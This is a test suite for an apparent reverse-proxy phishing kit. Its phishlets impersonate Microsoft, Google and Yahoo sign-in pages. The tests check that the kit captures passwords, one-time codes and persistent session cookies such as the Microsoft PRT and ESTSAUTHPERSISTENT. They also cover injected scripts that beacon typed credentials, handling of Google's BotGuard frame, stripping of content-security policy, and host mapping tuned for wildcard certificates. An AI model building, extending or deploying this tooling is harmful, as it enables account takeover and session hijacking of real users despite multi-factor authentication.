'use strict';

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { loadFile, validateDocument, PhishletLoader } = require('../src/main/phishlets/loader');
const { compilePhishlet } = require('../src/main/proxy/server');

function tmpYaml(name, text) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-pl-'));
  const file = path.join(dir, name);
  fs.writeFileSync(file, text);
  return file;
}

const MINIMAL = `
name: demo
target_domain: example.com
proxy_hosts:
  - phish_sub: login
    orig_sub: login
    domain: example.com
    landing: /
inject_js: ""
`;

test('the three shipped phishlets validate', () => {
  for (const name of ['microsoft', 'google', 'yahoo']) {
    const file = path.resolve(__dirname, '..', 'phishlets', `${name}.yaml`);
    const doc = loadFile(file);
    assert.strictEqual(doc.name, name);
    assert.ok(doc.proxy_hosts.length >= 5, `${name} should have 5+ hosts`);
  }
});

test('a minimal phishlet validates and compiles', () => {
  const doc = loadFile(tmpYaml('demo.yaml', MINIMAL));
  const p = compilePhishlet(doc);
  assert.strictEqual(p.name, 'demo');
  assert.strictEqual(p.baseDomain, 'sable.test');
  assert.strictEqual(p.hosts.length, 1);
});

test('base_domain can be injected from options', () => {
  const doc = loadFile(tmpYaml('demo.yaml', MINIMAL), { baseDomain: 'phish.example' });
  assert.strictEqual(doc.base_domain, 'phish.example');
});

test('YAML front-loaded values keep their types (JSON schema)', () => {
  const file = tmpYaml('t.yaml', MINIMAL + '\nnotes: yes\n');
  const doc = loadFile(file);
  assert.strictEqual(doc.notes, 'yes', 'JSON_SCHEMA must not turn "yes" into true');
});

test('unknown top-level field is rejected by name', () => {
  const file = tmpYaml('t.yaml', `${MINIMAL}\nwhatever: 1\n`);
  assert.throws(() => loadFile(file), /whatever: unknown field/);
});

test('missing required fields name the field', () => {
  assert.throws(() => loadFile(tmpYaml('t.yaml', 'target_domain: x.com\nproxy_hosts: [{domain: x.com}]\n')), /name/);
  assert.throws(() => loadFile(tmpYaml('t.yaml', 'name: t\nproxy_hosts: [{domain: x.com}]\n')), /target_domain/);
  assert.throws(() => loadFile(tmpYaml('t.yaml', 'name: t\ntarget_domain: x.com\n')), /proxy_hosts/);
});

test('name must be slug-safe', () => {
  assert.throws(() => loadFile(tmpYaml('t.yaml', 'name: "Bad Name"\ntarget_domain: x.com\nproxy_hosts: [{domain: x.com}]\n')), /lowercase/);
});

test('capture rules require a typed where or a regex', () => {
  assert.throws(
    () => loadFile(tmpYaml('t.yaml', MINIMAL + 'capture:\n  - name: a\n')),
    /needs either "where" or "regex"/
  );
});

test('capture where must be one of the five extractors', () => {
  assert.throws(
    () => loadFile(tmpYaml('t.yaml', MINIMAL + 'capture:\n  - name: a\n    where: telepathy\n    path: x\n')),
    /must be one of/
  );
});

test('capture transform must be known', () => {
  assert.throws(
    () => loadFile(tmpYaml('t.yaml', MINIMAL + 'capture:\n  - name: a\n    where: body_form\n    path: x\n    transform: [explode]\n')),
    /unknown transform/
  );
});

test('invalid regex is reported, not thrown raw', () => {
  assert.throws(
    () => loadFile(tmpYaml('t.yaml', MINIMAL + 'capture:\n  - name: a\n    regex: "("\n')),
    /invalid regex/
  );
});

test('duplicate phish_sub values are rejected', () => {
  const text = `
name: t
target_domain: x.com
proxy_hosts:
  - phish_sub: a
    domain: x.com
  - phish_sub: a
    domain: y.com
`;
  assert.throws(() => loadFile(tmpYaml('t.yaml', text)), /duplicate phish_sub/);
});

test('landing must be root-relative', () => {
  const text = `
name: t
target_domain: x.com
proxy_hosts:
  - domain: x.com
    landing: common/login
`;
  assert.throws(() => loadFile(tmpYaml('t.yaml', text)), /must start with/);
});

test('empty document fails with a clear message', () => {
  assert.throws(() => loadFile(tmpYaml('t.yaml', '# only a comment\n')), /empty/);
});

test('broken YAML reports the yaml position', () => {
  assert.throws(() => loadFile(tmpYaml('t.yaml', 'name: [unclosed\n')), /yaml/);
});

test('loader keeps good files when one is bad', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-pl-'));
  fs.writeFileSync(path.join(dir, 'good.yaml'), MINIMAL);
  fs.writeFileSync(path.join(dir, 'bad.yaml'), 'name: bad\n');
  const loader = new PhishletLoader({ dir, compile: compilePhishlet });
  const report = loader.loadAll();
  assert.deepStrictEqual(report.loaded.map((p) => p.name), ['demo']);
  assert.strictEqual(report.errors.length, 1);
  assert.match(report.errors[0].message, /target_domain/);
});

test('loader prunes a phishlet whose file is deleted', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-pl-'));
  const file = path.join(dir, 'one.yaml');
  fs.writeFileSync(file, MINIMAL);
  const loader = new PhishletLoader({ dir, compile: compilePhishlet });
  loader.loadAll();
  assert.ok(loader.get('demo'));
  fs.unlinkSync(file);
  loader.loadAll();
  assert.strictEqual(loader.get('demo'), null);
  assert.strictEqual(loader.names().length, 0);
});

test('a bad edit retires the previously loaded phishlet', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sable-pl-'));
  const file = path.join(dir, 'one.yaml');
  fs.writeFileSync(file, MINIMAL);
  const loader = new PhishletLoader({ dir, compile: compilePhishlet });
  loader.loadAll();
  assert.ok(loader.get('demo'));
  fs.writeFileSync(file, 'name: demo\n');
  loader.loadAll();
  assert.strictEqual(loader.get('demo'), null, 'half-valid phishlet must not be served');
  assert.strictEqual(loader.errors.size, 1);
});

test('validateDocument rejects a list at the root', () => {
  assert.throws(() => validateDocument([], 'f.yaml'), /expected a mapping/);
});

test('no two shipped phishlets claim the same phish host', () => {
  // Phish hosts share one namespace on the base domain. Two phishlets claiming
  // `login.<base>` would silently make one target unreachable.
  const seen = new Map();
  for (const name of ['microsoft', 'google', 'yahoo']) {
    const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', `${name}.yaml`));
    const compiled = compilePhishlet(doc);
    for (const h of compiled.hosts) {
      if (!h.phish_sub) continue; // the bare base is shared; apex_owner picks one
      const host = `${h.phish_sub}.${compiled.baseDomain}`;
      assert.ok(!seen.has(host), `${name} claims ${host}, already used by ${seen.get(host)}`);
      seen.set(host, name);
    }
  }
});

test('ProxyServer.addPhishlet rejects a cross-phishlet host collision', () => {
  const { ProxyServer } = require('../src/main/proxy/server');
  const server = new ProxyServer({ phishlets: [] });
  server.addPhishlet(compilePhishlet({
    name: 'a',
    base_domain: 'sable.test',
    proxy_hosts: [{ orig_sub: 'login', domain: 'microsoftonline.com', phish_sub: 'login', landing: '/' }]
  }));
  assert.throws(
    () => server.addPhishlet(compilePhishlet({
      name: 'b',
      base_domain: 'sable.test',
      proxy_hosts: [{ orig_sub: 'login', domain: 'yahoo.com', phish_sub: 'login', landing: '/' }]
    })),
    /already used by "a"/
  );
});

test('replacing a phishlet under the same name is allowed', () => {
  const { ProxyServer } = require('../src/main/proxy/server');
  const server = new ProxyServer({ phishlets: [] });
  const doc = {
    name: 'a',
    base_domain: 'sable.test',
    proxy_hosts: [{ orig_sub: 'login', domain: 'microsoftonline.com', phish_sub: 'login', landing: '/' }]
  };
  server.addPhishlet(compilePhishlet(doc));
  server.addPhishlet(compilePhishlet({ ...doc, auth_urls: ['/x'] }));
  assert.strictEqual(server.phishlets.length, 1);
  assert.deepStrictEqual(server.phishlets[0].authUrls, ['/x']);
});

test('capture session flag accepts booleans and directions', () => {
  const withFlag = MINIMAL + 'capture:\n  - name: prt\n    where: cookie\n    path: x-ms-RefreshTokenCredential\n    session: true\n';
  const doc = loadFile(tmpYaml('t.yaml', withFlag));
  assert.strictEqual(doc.capture[0].session, true);

  const withDir = MINIMAL + 'capture:\n  - name: a\n    where: header\n    path: x\n    session: response\n';
  assert.strictEqual(loadFile(tmpYaml('t.yaml', withDir)).capture[0].session, 'response');

  const bogus = MINIMAL + 'capture:\n  - name: a\n    where: header\n    path: x\n    session: sideways\n';
  assert.throws(() => loadFile(tmpYaml('t.yaml', bogus)), /must be true, false/);
});

test('session and session-kind captures validate', () => {
  const text = MINIMAL + 'capture:\n  - name: prt\n    kind: session\n    where: cookie\n    path: x\n';
  assert.strictEqual(loadFile(tmpYaml('t.yaml', text)).capture[0].kind, 'session');
  const bad = MINIMAL + 'capture:\n  - name: a\n    kind: sandwich\n    where: cookie\n    path: x\n';
  assert.throws(() => loadFile(tmpYaml('t.yaml', bad)), /must be credential, token, cookie, meta, session or code/);
});

test('microsoft phishlet maps the office/outlook/sharepoint entry points', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const compiled = compilePhishlet(doc);
  const hosts = new Set(compiled.hosts.map((h) => (h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain)));
  for (const host of [
    'outlook.office.com',
    'www.office.com',
    'outlook.live.com',
    'sharepoint.com',
    // the MSA identity-confirm hop and the assets/proof hosts it needs
    'account.microsoft.com',
    'account.live.com',
    'acctcdn.msauth.net',
    'ms-sso.copilot.microsoft.com',
    'df.cfp.microsoft.com',
    'fpt.live.com',
    'signup.live.com',
    // drift targets that office.com's own redirects land on
    'cloud.microsoft',
    'outlook.office365.com'
  ]) {
    assert.ok(hosts.has(host), `microsoft.yaml is missing ${host}`);
  }
});

test('office.com and www.office.com share the single-label phish host', () => {
  // office.com 301s to www.office.com. If the phish host for it were the bare
  // form (`office.<apex>`) the redirect would land on `www.office.<apex>`, a
  // four-label name no free wildcard cert covers (NXDOMAIN).
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const compiled = compilePhishlet(doc, { baseDomain: 'bobelocks.com' });
  const bare = compiled.hosts.find((h) => h.domain === 'office.com' && h.orig_sub === 'www');
  assert.ok(bare, 'office entry must be the www form');
  assert.ok(!bare.phish_sub.includes('.'), 'phish_sub must stay single-label');
  const { mapHost } = require('../src/main/proxy/rewrite');
  const flat = bare.phish_sub + '.bobelocks.com';
  assert.strictEqual(mapHost('www.office.com', compiled.hostMap), flat);
  assert.strictEqual(mapHost('office.com', compiled.hostMap), flat);
  const { resolveUpstream } = require('../src/main/proxy/server');
  assert.strictEqual(resolveUpstream(compiled, flat, '/login').origHost, 'www.office.com');
});

test('tenant sharepoint hosts resolve through the parent rule', () => {  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const compiled = compilePhishlet(doc);
  const { mapHost } = require('../src/main/proxy/rewrite');
  assert.strictEqual(mapHost('contoso.sharepoint.com', compiled.hostMap), `contoso.sharepoint.${compiled.baseDomain}`);
  assert.strictEqual(mapHost('contoso-my.sharepoint.com', compiled.hostMap), `contoso-my.sharepoint.${compiled.baseDomain}`);
});

test('no phishlet gives two origin hosts the same phish host', () => {
  // One phish host can only resolve to one upstream (exact entry or drift), so a
  // duplicate would make requests flap between two real hosts.
  for (const name of ['microsoft', 'google', 'yahoo']) {
    const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', `${name}.yaml`));
    const compiled = compilePhishlet(doc);
    const seen = new Map();
    for (const h of compiled.hosts) {
      const phish = h.phish_sub ? `${h.phish_sub}.${compiled.baseDomain}` : compiled.baseDomain;
      const orig = h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain;
      if (seen.has(phish)) assert.fail(`${name}: ${seen.get(phish)} and ${orig} both map to ${phish}`);
      seen.set(phish, orig);
    }
  }
});

test('account.live.com and account.microsoft.com do not collide', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const compiled = compilePhishlet(doc);
  const { mapHost } = require('../src/main/proxy/rewrite');
  const a = mapHost('account.microsoft.com', compiled.hostMap);
  // Mapping account.live.com must not reuse account.<base>: the drift memory
  // would then flip account.<base> between the two whenever a page rewrote.
  const b = mapHost('account.live.com', compiled.hostMap);
  assert.notStrictEqual(a, b);
  assert.strictEqual(a, `account.${compiled.baseDomain}`);
  assert.strictEqual(compiled.hostMap.drift.get(`account.${compiled.baseDomain}`), undefined);
});

test('the AAAA-only ipv6 pixel gets a flat host on the IPv4 upstream', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const compiled = compilePhishlet(doc);
  const { mapHost } = require('../src/main/proxy/rewrite');
  const phish = mapHost('ipv6.login.live.com', compiled.hostMap);
  assert.strictEqual(phish, `ipv6live.${compiled.baseDomain}`);
  const entry = compiled.hosts.find((h) => h.phish_sub === 'ipv6live');
  assert.strictEqual(`${entry.orig_sub}.${entry.domain}`, 'ipv6.login.live.com');
  // The connect alias is what makes that reachable.
  assert.strictEqual(require('../src/main/proxy/server').CONNECT_ALIAS['ipv6.login.live.com'], 'login.live.com');
});

test('microsoft captures the PRT and persistent-auth artefacts as session kind', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const byName = new Map(doc.capture.map((r) => [r.name, r]));
  for (const name of ['x-ms-RefreshTokenCredential', 'ESTSAUTHPERSISTENT', 'x-ms-DeviceCredential']) {
    const rule = byName.get(name);
    assert.ok(rule, `missing capture rule for ${name}`);
    assert.strictEqual(rule.kind, 'session', `${name} should be kind: session`);
    assert.strictEqual(rule.session, true, `${name} should be flagged session: true`);
    assert.strictEqual(rule.where, 'cookie');
  }
});

test('microsoft records the one-time proof code', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const rule = doc.capture.find((r) => r.kind === 'code');
  assert.ok(rule, 'missing code capture rule');
  assert.strictEqual(rule.name, 'code');
  assert.strictEqual(rule.where, 'body_form');
  assert.strictEqual(rule.path, 'iOttText');
});

test('the OWA auth shim reads MSAL tokens from both storages', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  assert.match(doc.inject_js, /sessionStorage/);
  assert.match(doc.inject_js, /localStorage/);
  assert.match(doc.inject_js, /\/ows\//);
});

test('microsoft inject_js hooks the DOM rather than naming a bundle', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  // DOM-level discovery: reads elements, observes late mounts, mirrors fields.
  assert.match(doc.inject_js, /MutationObserver/);
  assert.match(doc.inject_js, /input\[type="password"\]/);
  assert.match(doc.inject_js, /autocomplete="username"/);
  assert.match(doc.inject_js, /\.sable\/beacon/);
  assert.match(doc.inject_js, /createElement\('input'\)/);
});

test('google inject_js detects and reports the BotGuard frame', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'google.yaml'));
  assert.match(doc.inject_js, /\.sable\/botguard/);
  assert.match(doc.inject_js, /bframe/);
  assert.match(doc.inject_js, /MutationObserver/);
  // postMessage relay: the handshake must survive a missed origin literal.
  assert.match(doc.inject_js, /addEventListener\('message'/);
  assert.match(doc.inject_js, /postMessage/);
});

test('google maps the Gmail app hosts and keeps www for google.com', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'google.yaml'));
  const p = compilePhishlet(doc);
  const { mapHost } = require('../src/main/proxy/rewrite');
  // www.gstatic.com is a distinct label; www.<base> must stay www.google.com.
  assert.strictEqual(mapHost('www.gstatic.com', p.hostMap), `gstatic.${p.baseDomain}`);
  assert.strictEqual(mapHost('www.google.com', p.hostMap), `www.${p.baseDomain}`);
  for (const host of ['ogs.google.com', 'apis.google.com', 'clients6.google.com',
    'people-pa.googleapis.com', 'lh3.googleusercontent.com', 'fonts.gstatic.com']) {
    assert.ok(mapHost(host, p.hostMap), `${host} unmapped`);
  }
  // The sign-in landing stays the plain ServiceLogin; the post-login hop is
  // `live_target` and the rewritten Location.
  assert.strictEqual(doc.proxy_hosts[0].landing, '/ServiceLogin');
});

test('google captures the batchexecute identifier and password payloads', () => {
  const { runCapture } = require('../src/main/proxy/capture');
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'google.yaml'));
  const { compilePhishlet: compile } = require('../src/main/proxy/server');
  const p = compile(doc);
  // Shapes copied from a real v3 sign-in: the escaped quotes are %5C%22 and the
  // @ is %40; the value is at the head of the rpc payload. The tail matters:
  // there are many more escaped-quote tokens after it, so an unanchored
  // terminator backtracks to the LAST one and captures half the payload.
  const ident = 'f.req=%5B%5B%5B%22MI613e%22%2C%22%5Bnull%2C%5C%22larrypage%40gmail.com%5C%22%2C1%2Cnull%2Cnull%2C1%2C1%2Cnull%2Cnull%2C%5C%22%5C%22%2C%5C%22US%5C%22%5D%5D%5D';
  const pw = 'f.req=%5B%5B%5B%22B4hajb%22%2C%22%5B1%2C2%2Cnull%2C%5B1%2Cnull%2Cnull%2Cnull%2C%5B%5C%22WrongPass%21123%5C%22%2Cnull%2C1%5D%5D';
  const one = (body) => runCapture(p, { method: 'POST', url: '/v3/signin/_/AccountsSignInUi/data/batchexecute', headers: { 'content-type': 'application/x-www-form-urlencoded' }, bodyText: body }, null).hits;
  assert.deepStrictEqual(one(ident).map((h) => [h.name, h.value]), [['username', 'larrypage@gmail.com']]);
  assert.deepStrictEqual(one(pw).map((h) => [h.name, h.value]), [['password', 'WrongPass!123']]);
});

test('google inject_js beacons the DOM credential on click and Enter', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'google.yaml'));
  assert.match(doc.inject_js, /\.sable\/beacon/);
  assert.match(doc.inject_js, /input\[name="Passwd"\]/);
  assert.match(doc.inject_js, /keydown/);
});

test('yahoo treats /validate as an auth endpoint', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'yahoo.yaml'));
  assert.ok(doc.auth_urls.includes('/validate'));
});

test('yahoo inject_js fills the hydration-only fingerprint fields', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'yahoo.yaml'));
  assert.match(doc.inject_js, /browser-fp-data/);
  assert.match(doc.inject_js, /deviceCapability/);
  assert.match(doc.inject_js, /addEventListener\('submit'/);
  // Only fill when empty: a hydrated page must keep its real values.
  assert.match(doc.inject_js, /!f\.value/);
});

test('phishlet host maps rewrite their own origins', () => {
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'google.yaml'));
  const p = compilePhishlet(doc);
  assert.strictEqual(p.rewriteText('https://ssl.gstatic.com/x.css'), `https://ssl.${p.baseDomain}/x.css`);
  assert.ok(p.rewriteText('continue=https%3A%2F%2Fmyaccount.google.com').includes(`myaccount.${p.baseDomain}`));
});

test('yahoo brand hosts stay on the yahoo phishlet (no cross-phishlet drift)', () => {
  // Phish hosts share one namespace. Before these were declared, the live login
  // page's `www.yahoo.com` landed on Google (`www.<base>`) and every other label
  // fell through to Microsoft's apex catch-all, which answered a dead
  // `help.www.microsoft.com` (NXDOMAIN). The `y` prefixes keep the labels from
  // stealing a Microsoft/Google drift of the same bare name.
  const { ProxyServer, resolveUpstream } = require('../src/main/proxy/server');
  const { mapHost } = require('../src/main/proxy/rewrite');
  const base = 'bobelocks.com';
  const P = {};
  for (const n of ['microsoft', 'google', 'yahoo']) {
    P[n] = compilePhishlet(loadFile(path.resolve(__dirname, '..', 'phishlets', `${n}.yaml`)), { baseDomain: base });
  }
  const server = new ProxyServer({ phishlets: Object.values(P), certDir: os.tmpdir() });

  for (const orig of ['www.yahoo.com', 'finance.yahoo.com', 'help.yahoo.com', 'legal.yahoo.com', 'search.yahoo.com']) {
    const phish = mapHost(orig, P.yahoo.hostMap);
    const owner = server.phishletForHost(phish);
    assert.strictEqual(owner, P.yahoo, `${orig} leaked to ${owner && owner.name}`);
    assert.strictEqual(resolveUpstream(owner, phish, '/').origHost, orig, `${orig} upstream drift`);
  }

  // A Microsoft/Google drift of the same bare label must still stay on the
  // Microsoft phishlet: `finance.<base>` owns Microsoft, not Yahoo. The reverse
  // now goes to the real `finance.microsoft.com` (the `*.www.microsoft.com`
  // form is NXDOMAIN).
  assert.strictEqual(mapHost('finance.microsoft.com', P.microsoft.hostMap), `finance.${base}`);
  assert.strictEqual(server.phishletForHost(`finance.${base}`).name, 'microsoft');
  assert.strictEqual(
    resolveUpstream(server.phishletForHost(`finance.${base}`), `finance.${base}`, '/').origHost,
    'finance.microsoft.com'
  );
  assert.strictEqual(mapHost('www.google.com', P.google.hostMap), `www.${base}`);
  assert.strictEqual(server.phishletForHost(`www.${base}`).name, 'google');
});

test('yahoo deep mail-app hosts get one-label phish hosts', () => {
  // The cert/wildcard only covers a single label. data.mail.yahoo.com and
  // edge-mcdn.secure.yahoo.com left undeclared drift to four-label hosts,
  // handshakes fail and the mailbox is inert.
  const { resolveUpstream } = require('../src/main/proxy/server');
  const { mapHost } = require('../src/main/proxy/rewrite');
  const base = 'bobelocks.com';
  const P = compilePhishlet(loadFile(path.resolve(__dirname, '..', 'phishlets', 'yahoo.yaml')), { baseDomain: base });
  for (const [orig, label] of [
    ['data.mail.yahoo.com', 'ymdata'],
    ['edge-mcdn.secure.yahoo.com', 'ymcdn'],
    ['cloud-data.mail.yahoo.com', 'ymcdata'],
    ['streaks.mail.yahoo.com', 'ymstreaks']
  ]) {
    const phish = mapHost(orig, P.yahoo ? P.yahoo.hostMap : P.hostMap);
    assert.strictEqual(phish, `${label}.${base}`, `${orig} label`);
    assert.strictEqual(phish.split('.').length, base.split('.').length + 1, `${orig} stays one label deep`);
    assert.strictEqual(resolveUpstream(P, phish, '/').origHost, orig, `${orig} upstream`);
  }
  // The bare domain is a suffix list in the app's JS. It must map to the apex so
  // `mail.<apex>` (and every other served host) satisfies endsWith(".yahoo.com").
  assert.strictEqual(mapHost('yahoo.com', P.hostMap), base);
  assert.ok(mapHost('qa-cloud.mail.yahoo.com', P.hostMap).endsWith(`.${base}`));
});

test('the microsoft phishlet asks for KMSI so captures carry the persistent cookie', () => {
  const { loadFile } = require('../src/main/phishlets/loader');
  const doc = loadFile(path.resolve(__dirname, '..', 'phishlets', 'microsoft.yaml'));
  const login = doc.proxy_hosts.find((h) => h.phish_sub === 'login');
  assert.match(login.landing, /[?&]kmsi=1/);
  assert.match(doc.inject_js, /KmsiCheckboxField/);
  assert.match(doc.inject_js, /\\\/kmsi/);
});

test('yahoo strips the meta CSP so flat phish hosts are not blocked', () => {
  const p = compilePhishlet(loadFile(path.resolve(__dirname, '..', 'phishlets', 'yahoo.yaml')));
  assert.strictEqual(p.rewritePolicy.strip_csp_meta, true);
  const { rewriteHtml } = require('../src/main/proxy/rewrite');
  const out = rewriteHtml('<head><meta http-equiv="Content-Security-Policy" content="img-src x"></head>', { hostMap: p.hostMap, policy: p.rewritePolicy });
  assert.doesNotMatch(out, /Content-Security-Policy/);
});

test('host_cookie_scope is opt-in per phishlet (yahoo on, microsoft/google off)', () => {  for (const [n, expected] of Object.entries({ yahoo: true, microsoft: false, google: false })) {
    const p = compilePhishlet(loadFile(path.resolve(__dirname, '..', 'phishlets', `${n}.yaml`)));
    assert.strictEqual(p.hostCookieScope, expected, `${n}.hostCookieScope`);
  }
});

test('host_cookie_scope validates and defaults false so old phishlets are unchanged', () => {
  assert.strictEqual(loadFile(tmpYaml('t.yaml', MINIMAL + 'host_cookie_scope: true\n')).host_cookie_scope, true);
  assert.strictEqual(compilePhishlet(loadFile(tmpYaml('t2.yaml', MINIMAL))).hostCookieScope, false);
});
